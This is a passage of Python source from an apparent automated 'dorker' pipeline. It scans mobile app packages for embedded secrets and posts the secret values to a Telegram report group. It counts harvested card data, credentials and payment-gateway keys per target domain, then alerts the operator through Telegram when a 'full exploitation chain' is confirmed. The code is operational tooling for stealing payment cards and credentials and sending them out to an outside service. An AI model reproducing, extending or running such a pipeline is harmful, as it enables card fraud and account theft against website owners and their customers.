                                    f"{emoji} <b>MOBILE APP VULNERABILITY</b>\n\n"
                                    f"<b>App:</b> {analysis.app_name}\n"
                                    f"<b>Package:</b> <code>{analysis.package_name[:50]}</code>\n"
                                    f"<b>Type:</b> {'Shopping' if analysis.is_shopping_app else 'Payment' if analysis.is_payment_app else 'Other'}\n"
                                    f"<b>Version:</b> {analysis.version}\n"
                                    f"<b>Risk Score:</b> <b>{analysis.risk_score:.0f}%</b>\n"
                                    f"<b>Secrets Found:</b> {len(analysis.secrets_found)}\n"
                                    f"<b>Exploitable:</b> {'✅ YES' if analysis.exploitable else '❌ NO'}"
                                )
                                
                                if analysis.secrets_found:
                                    message += f"\n\n<b>Top Secrets:</b>\n"
                                    for secret in analysis.secrets_found[:3]:
                                        message += f"• {secret.secret_type}: <code>{secret.value[:20]}...</code>\n"
                                
                                await self._send_to_report_group_safe(message)
                            except:
                                pass
                    
                except Exception as e:
                    self.logger.error(f"[Phase 7f] Error analyzing {app_path}: {e}")
            
            # Clear processed apps
            self._mobile_apps_to_scan = self._mobile_apps_to_scan[5:]
        
        except Exception as e:
            self.logger.error(f"[Phase 7f] Mobile scanning error: {e}")
    
    def add_mobile_app_to_queue(self, app_path: str):
        """Queue a mobile app for scanning.
        
        Args:
            app_path: Path to APK or IPA file
        """
        if app_path not in self._mobile_apps_to_scan:
            self._mobile_apps_to_scan.append(app_path)

    # ═══════════════ PHASE 7g: AUTONOMOUS THREAT CORRELATION ═══════════════

    async def _auto_threat_correlation(self, url: str):
        """Phase 7g: Correlate all findings for this URL into an exploitation chain.

        Runs after all other auto-processors so it sees the full picture per URL.
        Auto-escalates via DM when a complete chain is detected for the first time.
        """
        if get_correlator is None:
            return
        try:
            correlator = get_correlator(self.config.db_path if hasattr(self.config, "db_path") else "dorker.db")

            # Gather counts from DB for this URL's domain
            from urllib.parse import urlparse
            parsed = urlparse(url if url.startswith("http") else "http://" + url)
            domain = parsed.netloc.lower().lstrip("www.")

            # Quick per-domain count query
            try:
                import sqlite3
                db_path = self.config.db_path if hasattr(self.config, "db_path") else "dorker.db"
                conn = sqlite3.connect(db_path)
                cards = conn.execute(
                    "SELECT COUNT(*) FROM card_data WHERE url LIKE ?",
                    (f"%{domain}%",)
                ).fetchone()[0]
                creds = conn.execute(
                    "SELECT COUNT(*) FROM credentials WHERE url LIKE ?",
                    (f"%{domain}%",)
                ).fetchone()[0]
                secrets = conn.execute(
                    "SELECT COUNT(*) FROM found_secrets WHERE url LIKE ?",
                    (f"%{domain}%",)
                ).fetchone()[0]
                keys = conn.execute(
                    "SELECT COUNT(*) FROM gateway_keys WHERE url LIKE ?",
                    (f"%{domain}%",)
                ).fetchone()[0]
                conn.close()
            except Exception:
                cards = creds = secrets = keys = 0

            severity = "low"
            event = "url_processed"
            if cards > 0:
                severity = "critical"
                event = "card_found"
            elif creds > 0 or keys > 0:
                severity = "high"
                event = "cred_found" if creds > 0 else "key_found"
            elif secrets > 0:
                severity = "medium"
                event = "secret_found"

            was_complete_before = False
            existing = correlator.get_chain(domain)
            if existing:
                was_complete_before = existing.chain_complete

            chain = correlator.correlate_url(
                url=url,
                event_type=event,
                detail=f"cards={cards} creds={creds} secrets={secrets} keys={keys}",
                severity=severity,
                phase="7g",
                data={"cards": cards, "creds": creds, "secrets": secrets, "keys": keys},
            )

            self.logger.debug(
                f"[Phase 7g] {domain} — risk={chain.risk_score:.0f} "
                f"complete={chain.chain_complete} steps={len(chain.steps)}"
            )

            # Auto-escalate: first time chain becomes complete + high risk
            if chain.chain_complete and not was_complete_before and chain.risk_score >= 60:
                await self._send_chain_alert(chain)

        except Exception as e:
            self.logger.debug(f"[Phase 7g] Correlation error: {e}")

    async def _send_chain_alert(self, chain):
        """DM the operator when a full exploitation chain is confirmed."""
        try:
            bot = getattr(self, "_bot", None) or getattr(self, "telegram_bot", None)
            chat_id = getattr(self, "_report_chat_id", None) or getattr(self, "telegram_chat_id", 6710320744)
            if bot is None:
                return
            msg = (
                f"🚨 <b>FULL CHAIN CONFIRMED</b> 🚨\n\n"
                f"<b>Target:</b> {chain.domain}\n"
                f"<b>Risk:</b> {chain.risk_score:.0f}/100\n"
                f"<b>Cards:</b> {chain.cards_found}  |  "
                f"<b>Creds:</b> {chain.creds_found}  |  "
                f"<b>Keys:</b> {chain.keys_found}\n"
                f"<b>Steps:</b> {len(chain.steps)}\n"
                f"<b>Tags:</b> {', '.join(chain.tags[:6]) or 'none'}\n\n"
                f"Use /correlate {chain.domain} for full report."
            )
            await bot.send_message(chat_id=chat_id, text=msg, parse_mode="HTML")
            self.logger.info(f"[Phase 7g] Chain alert sent for {chain.domain}")
        except Exception as e:
            self.logger.debug(f"[Phase 7g] Alert send error: {e}")

    def pause(self):
        """Pause the pipeline."""
        self.paused = True
        self.logger.info("[Pipeline] Paused")
    
    def resume(self):
        """Resume the pipeline."""
        self.paused = False
        self.logger.info("[Pipeline] Resumed")
    
    def get_stats(self) -> dict:
        """Get pipeline statistics."""
        return {
            "running": self.running,
            "paused": self.paused,
            "stats": self.stats,
            "memory": self.memory_monitor.get_stats(),
            "cache": {
                "size": self.response_cache.size,
                "hits": self.response_cache.hits,
                "misses": self.response_cache.misses,
            }
        }
    
    def set_telegram_context(self, bot, chat_id: int, report_group_id: int = None):
        """Set Telegram bot context for reporting.
        
        Args:
            bot: Telegram bot instance
            chat_id: Primary chat ID
            report_group_id: Group ID for auto-posting sensitive findings (Phase 7a/7b/7c)
        """
        self.telegram_bot = bot
        self.telegram_chat_id = chat_id
        self._bot = bot  # For auto-reporting
        self._report_chat_id = report_group_id or chat_id  # Default to primary chat
        self.logger.info(f"[Pipeline] Telegram reporting to chat {chat_id}, group {self._report_chat_id}")

